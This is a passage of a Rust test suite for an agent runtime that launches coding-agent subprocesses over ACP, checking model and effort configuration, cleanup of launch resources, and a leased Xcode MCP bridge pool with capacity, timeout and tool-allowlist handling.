                headers: [("Authorization".to_string(), "Bearer redacted".to_string())].into_iter().collect(),
            },
        }],
        ..adapter_test_request(&tmp, "codex")
    };
    let captured = build_session_new_params(&req, &AcpSessionConfig::default()).unwrap();
    let s = &captured["mcpServers"][0];
    assert_eq!((&s["name"], &s["type"], &s["url"]), (&json!("xcode-broker"), &json!("http"), &json!("http://127.0.0.1:8123/xcode-mcp/lease-1")));
    assert_eq!((&s["headers"][0]["name"], &s["headers"][0]["value"]), (&json!("Authorization"), &json!("Bearer redacted")));
    assert!(s.get("command").is_none());
}

#[cfg(unix)]
#[tokio::test]
async fn transport_sends_set_mode_after_session_new_when_configured() {
    let tmp = tempfile::tempdir().unwrap();
    let observed_mode_path = tmp.path().join("observed-mode.txt");
    let child = spawn_piped(&fixture::create_set_mode_script(tmp.path(), &observed_mode_path));
    let req = adapter_test_request(&tmp, "claude");
    let config = AcpSessionConfig { set_mode_after_session_new: true, ..AcpSessionConfig::default() };
    let mut session = AcpTransportSession::start(child, &req, &config).await.unwrap();
    assert_eq!(session.prompt(&req).await.unwrap().0, AgentStatus::Completed);
    session.close().await.unwrap();
    assert_eq!(std::fs::read_to_string(observed_mode_path).unwrap(), "bypassPermissions");
}

#[cfg(unix)]
#[tokio::test]
async fn transport_fails_when_required_config_option_is_rejected() {
    let tmp = tempfile::tempdir().unwrap();
    let child = spawn_piped(&fixture::create_reject_required_config_option_script(tmp.path()));
    let req = ExecutionRequest { model: Some("haiku".into()), ..adapter_test_request(&tmp, "claude") };
    let config = AcpSessionConfig {
        required_config_options: vec![("model".to_string(), "haiku".to_string())],
        ..AcpSessionConfig::default()
    };
    let err = AcpTransportSession::start(child, &req, &config).await.err().expect("must fail");
    assert!(err.to_string().contains("required session/set_config_option rejected for model"));
}

#[cfg(unix)]
#[tokio::test]
async fn transport_resolves_required_model_alias_from_session_config_options() {
    let tmp = tempfile::tempdir().unwrap();
    let child = spawn_piped(&fixture::create_model_config_alias_script(tmp.path()));
    let req = ExecutionRequest { model: Some("opus".into()), ..adapter_test_request(&tmp, "claude") };
    let config = AcpSessionConfig {
        required_config_options: vec![("model".to_string(), "opus".to_string())],
        ..AcpSessionConfig::default()
    };
    AcpTransportSession::start(child, &req, &config).await.expect("alias should resolve");
}

#[cfg(unix)]
#[tokio::test]
async fn codex_policy_effort_bypasses_provider_option_alias_resolution() {
    let tmp = tempfile::tempdir().unwrap();
    let observed_path = tmp.path().join("observed-exact-config.json");
    let child = spawn_piped(&fixture::create_exact_best_effort_config_script(tmp.path(), &observed_path, None));
    let request = codex_variant_request(&tmp);
    let spec = CodexAdapter::new_with_binary("/bin/codex-acp").prepare_session_new_spec(&request).unwrap();
    let mut session = AcpTransportSession::start(child, &request, &spec.as_config()).await.unwrap();
    assert_eq!(session.prompt(&request).await.unwrap().0, AgentStatus::Completed);
    session.close().await.unwrap();
    let observed: Value = serde_json::from_slice(&std::fs::read(observed_path).unwrap()).unwrap();
    assert_eq!(observed["model"], json!("gpt-5.6-sol"));
    assert_eq!(observed["config"], json!({"sessionId": "fixture-session-exact-config", "configId": "reasoning_effort", "value": "max"}));
}

#[cfg(unix)]
#[tokio::test]
async fn codex_policy_effort_rejection_is_best_effort_and_prompt_still_runs() {
    for rejection_code in [-32601, -32000] {
        let tmp = tempfile::tempdir().unwrap();
        let observed_path = tmp.path().join(format!("observed-rejected-config-{rejection_code}.json"));
        let child = spawn_piped(&fixture::create_exact_best_effort_config_script(tmp.path(), &observed_path, Some(rejection_code)));
        let request = codex_variant_request(&tmp);
        let spec = CodexAdapter::new_with_binary("/bin/codex-acp").prepare_session_new_spec(&request).unwrap();
        assert!(spec.required_config_options.is_empty());
        let mut session = AcpTransportSession::start(child, &request, &spec.as_config()).await.expect("best-effort");
        assert_eq!(session.prompt(&request).await.unwrap().0, AgentStatus::Completed);
        session.close().await.unwrap();
        assert!(observed_path.is_file());
    }
}

#[cfg(unix)]
#[tokio::test]
async fn codex_closed_effort_table_serializes_exactly_one_wire_lane() {
    let cases = [
        ("astra_policy_exact", Some("gpt-6-astra"), Some("high"), "gpt-6-astra", Some("high"), true),
        ("sol_6_1_policy_exact", Some("gpt-6.1-sol"), Some("high"), "gpt-6.1-sol", Some("high"), true),
        ("sol_6_1_policy_ultra", Some("gpt-6.1-sol"), Some("ultra"), "gpt-6.1-sol", Some("ultra"), true),
        ("sol_6_policy_exact", Some("gpt-6-sol"), Some("high"), "gpt-6-sol", Some("high"), true),
        ("luna_6_policy_exact", Some("gpt-6-luna"), Some("high"), "gpt-6-luna", Some("high"), true),
        ("luna_6_policy_unsupported", Some("gpt-6-luna"), Some("ultra"), "gpt-6-luna", Some("ultra"), false),
        ("policy_exact", Some("gpt-5.6-sol"), Some("max"), "gpt-5.6-sol", Some("max"), true),
        ("policy_unsupported", Some("gpt-5.6-luna"), Some("ultra"), "gpt-5.6-luna", Some("ultra"), false),
        ("policy_case_varied_effort", Some("gpt-5.6-sol"), Some("HIGH"), "gpt-5.6-sol", Some("high"), false),
        ("policy_blank_effort", Some("gpt-5.6-sol"), Some(""), "gpt-5.6-sol", Some(""), false),
        ("generic", Some("gpt-5.6"), Some("high"), "gpt-5.6", Some("high"), false),
        ("custom", Some("custom-model"), Some("high"), "custom-model", Some("high"), false),
        ("combined", Some("gpt-5.6-sol/max"), None, "gpt-5.6-sol", Some("max"), false),
        ("explicit_over_suffix", Some("gpt-5.6-sol/max"), Some("ultra"), "gpt-5.6-sol", Some("ultra"), false),
        ("case_varied_model", Some("GPT-5.6-SOL"), Some("max"), "gpt-5.6-sol", Some("max"), false),
        ("bare_absent", Some("gpt-5.6-sol"), None, "gpt-5.6-sol", None, false),
        ("trailing_slash", Some("gpt-5.6-sol/"), None, "gpt-5.6-sol/", None, false),
        ("default_absent", None, None, "gpt-5.6", None, false),
    ];
    for (name, model, effort, expected_model, expected_effort, exact_lane) in cases {
        let tmp = tempfile::tempdir().unwrap();
        let observed_path = tmp.path().join(format!("observed-{name}.json"));
        let child = spawn_piped(&fixture::create_config_wire_recorder_script(tmp.path(), &observed_path));
        let mut request = codex_variant_request(&tmp);
        request.model = model.map(ToOwned::to_owned);
        request.effort = effort.map(ToOwned::to_owned);
        let spec = CodexAdapter::new_with_binary("/bin/codex-acp").prepare_session_new_spec(&request).unwrap();
        assert!(spec.required_config_options.is_empty(), "{name}");
        assert_eq!(!spec.exact_best_effort_config_options.is_empty(), exact_lane, "{name}");
        assert_eq!(
            usize::from(!spec.exact_best_effort_config_options.is_empty()) + usize::from(!spec.config_options.is_empty()),
            usize::from(expected_effort.is_some()),
            "{name} must enter exactly one effort lane"
        );
        let mut session = AcpTransportSession::start(child, &request, &spec.as_config()).await.unwrap();
        session.prompt(&request).await.unwrap();
        session.close().await.unwrap();
        let observed: Value = serde_json::from_slice(&std::fs::read(&observed_path).unwrap()).unwrap();
        assert_eq!((&observed["model"], &observed["prompt_count"]), (&json!(expected_model), &json!(1)), "{name}");
        let configs = observed["configs"].as_array().unwrap();
        assert_eq!(configs.len(), usize::from(expected_effort.is_some()), "{name}");
        if let Some(expected_effort) = expected_effort {
            assert_eq!((&configs[0]["configId"], &configs[0]["value"]), (&json!("reasoning_effort"), &json!(expected_effort)), "{name}");
        }
    }
}

#[cfg(unix)]
#[tokio::test]
async fn adapter_launch_and_session_specs_are_prepared_separately() {
    let tmp = tempfile::tempdir().unwrap();
    let req = ExecutionRequest { model: Some("gpt-5.4/high".into()), ..adapter_test_request(&tmp, "codex") };
    let codex = CodexAdapter::new_with_binary("/bin/codex-fixture");
    let session_spec = codex.prepare_session_new_spec(&req).unwrap();
    assert_eq!((session_spec.model.as_str(), session_spec.mode.as_str()), ("gpt-5.4", "full-access"));
    assert_eq!(session_spec.config_options, vec![("reasoning_effort".to_string(), "high".to_string())]);

    let mut resources = LaunchResourceGuard::default();
    let launch_spec = codex.prepare_launch_spec(&req, &mut resources).unwrap();
    assert_eq!(launch_spec.binary_path, "/bin/codex-fixture");
    assert!(launch_spec.env.iter().any(|(k, v)| k == "RUST_LOG" && v == "warn"));
    let cleanup_paths = resources.commit();
    assert_eq!(cleanup_paths.len(), 1);
    assert!(cleanup_paths[0].path.exists());
    std::fs::remove_dir_all(&cleanup_paths[0].path).unwrap();

    let claude = ClaudeAgentAdapter::new_with_binary("/bin/claude-fixture");
    let mut resources = LaunchResourceGuard::default();
    let launch_spec = claude.prepare_launch_spec(&req, &mut resources).unwrap();
    assert_eq!(launch_spec.binary_path, "/bin/claude-fixture");
    assert!(launch_spec.args.is_empty() && resources.commit().is_empty());

    for model in ["sonnet", "haiku"] {
        let mut claude_req = req.clone();
        claude_req.provider = "claude".into();
        claude_req.model = Some(model.into());
        let session_spec = claude.prepare_session_new_spec(&claude_req).unwrap();
        assert_eq!(session_spec.model, model);
        assert!(session_spec.required_config_options.contains(&("model".to_string(), model.to_string())));
    }
}

#[cfg(unix)]
#[tokio::test]
async fn launch_resource_guard_rolls_back_uncommitted_paths() {
    let tmp = tempfile::tempdir().unwrap();
    let rollback_path = tmp.path().join("runtime-home");
    std::fs::create_dir_all(&rollback_path).unwrap();
    {
        let mut guard = LaunchResourceGuard::default();
        guard.add_cleanup_path(&rollback_path);
    }
    assert!(!rollback_path.exists());
}

#[cfg(unix)]
#[tokio::test]
async fn launch_resources_are_cleaned_when_spawn_fails() {
    let tmp = tempfile::tempdir().unwrap();
    let missing_binary = tmp.path().join("missing-codex-acp");
    let req = ExecutionRequest { model: Some("gpt-5.4".into()), ..adapter_test_request(&tmp, "codex") };
    let adapter = CodexAdapter::new_with_binary(missing_binary.to_string_lossy().into_owned());
    let mut resources = LaunchResourceGuard::default();
    let mut launch_spec = adapter.prepare_launch_spec(&req, &mut resources).unwrap();
    let cleanup_paths = resources.commit();
    let cleanup_path = cleanup_paths[0].clone();
    assert!(cleanup_path.path.exists());
    launch_spec.cleanup_paths.extend(cleanup_paths);
    let session_spec = adapter.prepare_session_new_spec(&req).unwrap();
    let err = adapter.open_session_with_specs(&req, launch_spec, session_spec).await.err().expect("must fail");
    assert!(err.to_string().contains("spawn codex ACP subprocess"));
    assert!(!cleanup_path.path.exists());
}

#[cfg(unix)]
#[tokio::test]
async fn brokered_xcode_probe_fails_closed_when_provider_lacks_http_mcp() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_capability_probe_script(tmp.path(), false));
    let err = adapter.open_session(&brokered_xcode_request(&tmp, "claude")).await.err().expect("must fail");
    assert!(err.to_string().contains("provider_http_mcp_unsupported"));
    assert_eq!(std::fs::read_to_string(tmp.path().join("probe-stdio-count.txt")).unwrap().lines().count(), 1);
}

#[cfg(unix)]
#[tokio::test]
async fn brokered_xcode_probe_accepts_http_but_requires_lease_conversion() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_capability_probe_script(tmp.path(), true));
    let err = adapter.open_session(&brokered_xcode_request(&tmp, "claude")).await.err().expect("must fail");
    assert!(err.to_string().contains("must be converted to an HTTP lease before session/new"));
    assert_eq!(std::fs::read_to_string(tmp.path().join("probe-http-count.txt")).unwrap().lines().count(), 1);
}

#[cfg(unix)]
#[tokio::test]
async fn brokered_xcode_capability_cache_avoids_repeated_probe() {
    let tmp = tempfile::tempdir().unwrap();
    let adapter = ClaudeAgentAdapter::new_with_binary(fixture::create_capability_probe_script(tmp.path(), true));
    let cache = ProviderCapabilityCache::default();
    let req = brokered_xcode_request(&tmp, "claude");
    for _ in 0..2 {
        let err = adapter.open_session_with_capability_cache(&req, &cache).await.err().expect("must fail");
        assert!(err.to_string().contains("must be converted to an HTTP lease before session/new"));
    }
    assert_eq!(std::fs::read_to_string(tmp.path().join("probe-http-count.txt")).unwrap().lines().count(), 1);
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_attaches_capacity_checks_and_releases_leases() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = XcodeMcpBridgePool::new_with_sink(bridge_pool::config(), sink.clone());
    let req = brokered_xcode_request_with_exec(&tmp);

    let attachment = pool.attach_brokered_xcode_leases(&req).await.unwrap();
    assert_eq!((pool.active_lease_count().await, attachment.lease_ids.len()), (1, 1));
    assert_eq!(pool.lease_state(&attachment.lease_ids[0]).await, Some(XcodeMcpLeaseState::Reserved));
    assert!(attachment.request.brokered_xcode_intents().is_empty());
    let ResolvedMcpServerTransport::Http { url, headers } = &attachment.request.mcp_servers[0].transport else {
        panic!("brokered Xcode intent must be converted to HTTP transport");
    };
    assert!(url.starts_with("http://127.0.0.1:8123/xcode-mcp/lease-"));
    assert!(headers.get("Authorization").is_some_and(|v| v.starts_with("Bearer xcode-lease-")));

    assert!(pool.attach_brokered_xcode_leases(&req).await.unwrap_err().to_string().contains("xcode_mcp_capacity_exhausted"));
    pool.mark_lease_active(&attachment.lease_ids[0]).await.unwrap();
    assert_eq!(pool.lease_state(&attachment.lease_ids[0]).await, Some(XcodeMcpLeaseState::Active));
    pool.release_brokered_xcode_leases(&attachment.lease_ids).await.unwrap();
    assert_eq!((pool.active_lease_count().await, pool.lease_state(&attachment.lease_ids[0]).await), (0, None));

    let updates = sink.updates.lock().await;
    assert_eq!(updates.len(), 5);
    let reserved = expect_broker_obs(&updates[0]);
    assert_eq!((reserved.backend_start_disposition.as_str(), reserved.pool_id.as_deref(), &reserved.backend_failure_class), ("lease_reserved", Some("fixture-pool"), &None));
    assert!(reserved.http_endpoint.as_deref().is_some_and(|ep| !ep.contains("Bearer")));
    let capacity = expect_broker_obs(&updates[1]);
    assert_eq!((capacity.backend_start_disposition.as_str(), &capacity.backend_failure_class), ("capacity_rejected", &Some(XcodeRuntimeFailureClass::XcodeMcpCapacityExhausted)));
    assert_eq!(expect_broker_obs(&updates[2]).backend_start_disposition, "lease_active");
    assert_eq!(expect_broker_obs(&updates[3]).backend_start_disposition, "lease_closing");
    assert_eq!(expect_broker_obs(&updates[4]).backend_start_disposition, "lease_released");
}

#[cfg(unix)]
#[tokio::test(start_paused = true)]
async fn xcode_mcp_bridge_pool_records_slow_tools_list_without_human_action_claim() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = Arc::new(XcodeMcpBridgePool::new_with_sink_and_backend(
        XcodeMcpBridgePoolConfig { spawn_init_timeout: Duration::from_secs(10), ..bridge_pool::config() },
        sink.clone(),
        Arc::new(TestMcpBackend { tools_list_delay: Some(Duration::from_secs(6)), fail_tools_list: false, result: json!({"tools": []}), pid: None }),
    ));
    let lease_id = pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap().lease_ids[0].clone();
    let forward = {
        let pool = pool.clone();
        tokio::spawn(async move {
            pool.forward_json_rpc_request(&lease_id, json!({"jsonrpc":"2.0","id":2,"method":"tools/list"})).await.unwrap()
        })
    };
    tokio::task::yield_now().await;
    tokio::time::advance(Duration::from_secs(5)).await;
    tokio::task::yield_now().await;
    {
        let updates = sink.updates.lock().await;
        let slow = broker_obs_by_disposition(&updates, "backend_request_slow");
        assert_eq!((slow.len(), &slow[0].backend_failure_class), (1, &None));
        assert!(slow[0].status_update.as_deref().unwrap_or_default().contains("is still pending"));
    }
    tokio::time::advance(Duration::from_secs(1)).await;
    assert_eq!(forward.await.unwrap()["result"]["tools"].as_array().unwrap().len(), 0);
}

#[cfg(unix)]
#[tokio::test(start_paused = true)]
async fn xcode_mcp_bridge_pool_times_out_backend_request_after_action_required_budget() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = Arc::new(XcodeMcpBridgePool::new_with_sink_and_backend(
        XcodeMcpBridgePoolConfig { spawn_init_timeout: Duration::from_secs(10), ..bridge_pool::config() },
        sink.clone(),
        Arc::new(TestMcpBackend { tools_list_delay: Some(Duration::from_secs(60)), fail_tools_list: false, result: json!({"tools": []}), pid: None }),
    ));
    let lease_id = pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap().lease_ids[0].clone();
    let forward = {
        let pool = pool.clone();
        tokio::spawn(async move {
            pool.forward_json_rpc_request(&lease_id, json!({"jsonrpc":"2.0","id":2,"method":"tools/list"})).await
        })
    };
    tokio::task::yield_now().await;
    tokio::time::advance(Duration::from_secs(10)).await;
    tokio::task::yield_now().await;
    assert!(forward.await.unwrap().unwrap_err().to_string().contains("xcode_mcp_initialize_timeout"));
    let updates = sink.updates.lock().await;
    let timed_out = broker_obs_by_disposition(&updates, "backend_request_timeout");
    assert_eq!((timed_out.len(), &timed_out[0].backend_failure_class), (1, &Some(XcodeRuntimeFailureClass::XcodeMcpInitializeTimeout)));
}

#[cfg(unix)]
#[test]
fn xcode_mcp_broker_default_timeouts_allow_startup_without_provider_race() {
    let cfg = XcodeMcpBridgePoolConfig::default();
    assert!(cfg.spawn_init_timeout >= Duration::from_secs(10 * 60));
    assert!(cfg.first_connect_timeout >= Duration::from_secs(10 * 60));
    assert!(cfg.first_connect_timeout > cfg.spawn_init_timeout);
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_records_backend_request_observations() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = XcodeMcpBridgePool::new_with_sink_and_backend(
        XcodeMcpBridgePoolConfig { spawn_init_timeout: Duration::from_secs(1), ..bridge_pool::config() },
        sink.clone(),
        Arc::new(TestMcpBackend { tools_list_delay: None, fail_tools_list: true, result: json!({"ok": true}), pid: Some(54321) }),
    );
    let lease_id = &pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap().lease_ids[0];
    assert_eq!(pool.forward_json_rpc_request(lease_id, json!({"jsonrpc":"2.0","id":1,"method":"initialize"})).await.unwrap()["result"]["ok"], true);
    assert!(pool.forward_json_rpc_request(lease_id, json!({"jsonrpc":"2.0","id":2,"method":"tools/list"})).await.unwrap_err().to_string().contains("xcode_mcp_backend_crashed"));

    let updates = sink.updates.lock().await;
    let completed = broker_obs_by_disposition(&updates, "backend_request_completed");
    assert_eq!((completed.len(), completed[0].backend_process_id, completed[0].xcode_pid.as_deref(), completed[0].xcode_home_disposition.as_deref(), completed[0].xcode_tmpdir_disposition.as_deref()), (1, Some(54321), None, None, None));
    assert!(completed[0].backend_startup_latency_ms.is_some());

    let failed = broker_obs_by_disposition(&updates, "backend_request_failed");
    assert_eq!((failed.len(), &failed[0].backend_failure_class, failed[0].backend_process_id, failed[0].xcode_pid.as_deref(), failed[0].xcode_home_disposition.as_deref(), failed[0].xcode_tmpdir_disposition.as_deref()), (1, &Some(XcodeRuntimeFailureClass::PerLeaseBackend), Some(54321), None, None, None));
    assert!(failed[0].status_update.as_deref().is_some_and(|s| s.contains("tools/list")));
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_expires_reserved_first_connect_leases() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = XcodeMcpBridgePool::new_with_sink(
        XcodeMcpBridgePoolConfig { max_active_leases: 2, first_connect_timeout: Duration::from_millis(0), ..bridge_pool::config() },
        sink.clone(),
    );
    let attachment = pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap();
    assert_eq!(pool.cleanup_first_connect_timeouts().await.unwrap(), attachment.lease_ids);
    assert_eq!(pool.active_lease_count().await, 0);
    let updates = sink.updates.lock().await;
    assert_eq!(updates.len(), 2);
    let to = expect_broker_obs(&updates[1]);
    assert_eq!((to.backend_start_disposition.as_str(), &to.backend_failure_class), ("first_connect_timeout", &Some(XcodeRuntimeFailureClass::XcodeMcpFirstConnectTimeout)));
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_rejects_when_disabled() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = XcodeMcpBridgePool::new_with_sink(
        XcodeMcpBridgePoolConfig { max_queued_leases: 1, queue_timeout: Duration::from_secs(1), broker_disabled: true, ..bridge_pool::config() },
        sink.clone(),
    );
    assert!(pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap_err().to_string().contains("xcode_mcp_broker_disabled"));
    assert_eq!((pool.active_lease_count().await, pool.queued_lease_count()), (0, 0));
    let updates = sink.updates.lock().await;
    assert_eq!(updates.len(), 1);
    let disabled = expect_broker_obs(&updates[0]);
    assert_eq!((disabled.backend_start_disposition.as_str(), &disabled.backend_failure_class), ("broker_disabled", &Some(XcodeRuntimeFailureClass::BrokerInfrastructure)));
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_waits_for_queued_capacity() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = Arc::new(XcodeMcpBridgePool::new_with_sink(
        XcodeMcpBridgePoolConfig { max_queued_leases: 1, queue_timeout: Duration::from_secs(1), ..bridge_pool::config() },
        sink.clone(),
    ));
    let first = pool.attach_brokered_xcode_leases(&brokered_xcode_request_with_exec(&tmp)).await.unwrap();
    let second_req = brokered_xcode_request_with_exec(&tmp);
    let queued = {
        let pool = pool.clone();
        tokio::spawn(async move { pool.attach_brokered_xcode_leases(&second_req).await.unwrap() })
    };
    for _ in 0..50 {
        if pool.queued_lease_count() == 1 {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(pool.queued_lease_count(), 1);
    pool.release_brokered_xcode_leases(&first.lease_ids).await.unwrap();
    let second = timeout(Duration::from_secs(1), queued).await.unwrap().unwrap();
    assert_eq!((pool.queued_lease_count(), pool.active_lease_count().await, second.lease_ids.len()), (0, 1, 1));
    pool.release_brokered_xcode_leases(&second.lease_ids).await.unwrap();
    assert!(!broker_obs_by_disposition(&sink.updates.lock().await, "queue_waiting").is_empty());
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_times_out_queued_capacity() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let pool = XcodeMcpBridgePool::new_with_sink(
        XcodeMcpBridgePoolConfig { max_queued_leases: 1, ..bridge_pool::config() },
        sink.clone(),
    );
    let req = brokered_xcode_request_with_exec(&tmp);
    let first = pool.attach_brokered_xcode_leases(&req).await.unwrap();
    assert!(pool.attach_brokered_xcode_leases(&req).await.unwrap_err().to_string().contains("xcode_mcp_capacity_exhausted"));
    assert_eq!(pool.queued_lease_count(), 0);
    pool.release_brokered_xcode_leases(&first.lease_ids).await.unwrap();
    let updates = sink.updates.lock().await;
    let to = broker_obs_by_disposition(&updates, "queue_timeout");
    assert_eq!((to.len(), &to[0].backend_failure_class), (1, &Some(XcodeRuntimeFailureClass::XcodeMcpCapacityExhausted)));
}

#[cfg(unix)]
#[tokio::test]
async fn xcode_mcp_bridge_pool_enforces_per_lease_tool_policy() {
    let tmp = tempfile::tempdir().unwrap();
    let sink = Arc::new(bridge_pool::CollectingSink::default());
    let allowlists = BTreeMap::from([
        ("build-only".to_string(), BTreeSet::from(["xcode.build".to_string()])),
        ("test-only".to_string(), BTreeSet::from(["xcode.test".to_string()])),
    ]);
    let pool = XcodeMcpBridgePool::new_with_sink(
        XcodeMcpBridgePoolConfig { max_active_leases: 2, tool_allowlists_by_hash: allowlists, ..bridge_pool::config() },
        sink.clone(),
    );
    let attach_with_hash = |hash: &str| {
        let mut req = brokered_xcode_request_with_exec(&tmp);
        if let ResolvedMcpServerTransport::XcodeBrokerIntent { intent } = &mut req.mcp_servers[0].transport {
            intent.resolved_tool_allowlist_hash = Some(hash.to_string());
        }
        req
    };
    let build_lease = pool.attach_brokered_xcode_leases(&attach_with_hash("build-only")).await.unwrap().lease_ids[0].clone();
    let test_lease = pool.attach_brokered_xcode_leases(&attach_with_hash("test-only")).await.unwrap().lease_ids[0].clone();

    let tools = json!({"tools": [{"name": "xcode.build"}, {"name": "xcode.test"}, {"name": "xcode.clean"}]});
    let build_filtered = pool.filter_tools_list_result(&build_lease, tools.clone()).await.unwrap();
    assert_eq!((build_filtered["tools"].as_array().unwrap().len(), &build_filtered["tools"][0]["name"]), (1, &json!("xcode.build")));
    let test_filtered = pool.filter_tools_list_result(&test_lease, tools).await.unwrap();
    assert_eq!((test_filtered["tools"].as_array().unwrap().len(), &test_filtered["tools"][0]["name"]), (1, &json!("xcode.test")));

    pool.authorize_json_rpc_request(&build_lease, &json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "xcode.build"}})).await.unwrap();
    let err = pool.authorize_json_rpc_request(&build_lease, &json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "xcode.test"}})).await.unwrap_err();
    assert!(err.to_string().contains("xcode_mcp_tool_denied"));
    let updates = sink.updates.lock().await;
    let denied = broker_obs_by_disposition(&updates, "tool_call_denied")[0];
    assert_eq!(denied.lease_id.as_deref(), Some(build_lease.as_str()));
    assert!(denied.status_update.as_deref().is_some_and(|s| s.contains("xcode.test")));
    pool.authorize_json_rpc_request(&test_lease, &json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "xcode.test"}})).await.unwrap();
}

#[cfg(unix)]
#[tokio::test]
async fn runtime_manager_attaches_brokered_xcode_http_lease_before_session_new() {
    let tmp = tempfile::tempdir().unwrap();
    let capture_path = tmp.path().join("captured-session-new.json");
    let script = fixture::create_broker_attach_session_script(tmp.path(), &capture_path, None);
    let manager = AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(script))]);
    manager.set_xcode_broker_lease_attacher(Arc::new(FixtureLeaseAttacher {
        static_lease_id: Some("lease-fixture"),
        token_override: Some("Bearer fixture-redacted"),
        warmup_marker: None,
        released: None,
    }));
    let result = manager.start_session(brokered_xcode_request(&tmp, "claude")).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    let captured: Value = serde_json::from_str(&std::fs::read_to_string(capture_path).unwrap()).unwrap();
    let s = &captured["mcpServers"][0];
    assert_eq!((&s["name"], &s["type"], &s["url"]), (&json!("xcode-broker"), &json!("http"), &json!("http://127.0.0.1:8123/xcode-mcp/lease-fixture")));
    assert_eq!((&s["headers"][0]["name"], &s["headers"][0]["value"]), (&json!("Authorization"), &json!("Bearer fixture-redacted")));
    assert!(s.get("transport").is_none());
}

#[cfg(unix)]
#[tokio::test]
async fn runtime_manager_warms_brokered_xcode_lease_before_session_new() {
    let tmp = tempfile::tempdir().unwrap();
    let (capture_path, warmup_marker) = (tmp.path().join("captured-session-new.json"), tmp.path().join("warmup-ready.txt"));
    let script = fixture::create_broker_attach_session_script(tmp.path(), &capture_path, Some(&warmup_marker));
    let manager = AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(script))]);
    manager.set_xcode_broker_lease_attacher(Arc::new(FixtureLeaseAttacher {
        static_lease_id: Some("lease-warmup"),
        token_override: Some("Bearer fixture-redacted"),
        warmup_marker: Some(warmup_marker.clone()),
        released: None,
    }));
    let result = manager.start_session(brokered_xcode_request(&tmp, "claude")).await.unwrap();
    assert_eq!(result.status, AgentStatus::Completed);
    assert_eq!(std::fs::read_to_string(warmup_marker).unwrap(), "lease-warmup");
    let captured: Value = serde_json::from_str(&std::fs::read_to_string(capture_path).unwrap()).unwrap();
    assert_eq!(captured["mcpServers"][0]["type"], "http");
}

#[cfg(unix)]
#[tokio::test]
async fn runtime_manager_close_all_sessions_releases_brokered_xcode_leases_before_blocked_close() {
    let tmp = tempfile::tempdir().unwrap();
    let (close_seen, allow_close) = (tmp.path().join("close-seen.txt"), tmp.path().join("allow-close.txt"));
    let script = fixture::create_broker_attach_blocking_close_script(tmp.path(), &close_seen, &allow_close);
    let manager = Arc::new(AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(script))]));
    let released = Arc::new(Mutex::new(Vec::new()));
    manager.set_xcode_broker_lease_attacher(Arc::new(FixtureLeaseAttacher {
        static_lease_id: None,
        token_override: None,
        warmup_marker: None,
        released: Some(Arc::clone(&released)),
    }));
    for generation_id in ["generation-a", "generation-b"] {
        let mut req = brokered_xcode_request(&tmp, "claude");
        req.keep_session_alive = true;
        req.session_generation_id = Some(generation_id.to_string());
        let res = manager.start_session(req).await.unwrap();
        assert_eq!((res.status, res.session_generation_id.as_deref()), (AgentStatus::Completed, Some(generation_id)));
    }
    let close_task = {
        let manager = Arc::clone(&manager);
        tokio::spawn(async move { manager.close_all_sessions().await })
    };
    timeout(Duration::from_secs(5), async {
        loop {
            let mut ids = released.lock().await.clone();
            ids.sort();
            if ids == ["lease-generation-a", "lease-generation-b"] {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("leases must release before blocked close finishes");
    assert!(!close_task.is_finished());
    std::fs::write(&allow_close, "ok").unwrap();
    assert_eq!(timeout(Duration::from_secs(5), close_task).await.unwrap().unwrap(), 2);
    assert_eq!(std::fs::read_to_string(close_seen).unwrap().lines().count(), 2);
}

#[cfg(unix)]
#[tokio::test]
async fn runtime_manager_releases_brokered_xcode_lease_when_kept_session_fails() {
    let tmp = tempfile::tempdir().unwrap();
    let manager = AcpRuntimeManager::new_with_adapters(vec![Arc::new(ClaudeAgentAdapter::new_with_binary(fixture::create_fail_script(tmp.path())))]);
    let released = Arc::new(Mutex::new(Vec::new()));
    manager.set_xcode_broker_lease_attacher(Arc::new(FixtureLeaseAttacher {
        static_lease_id: Some("lease-failed"),
        token_override: Some("Bearer token-failed"),
        warmup_marker: None,
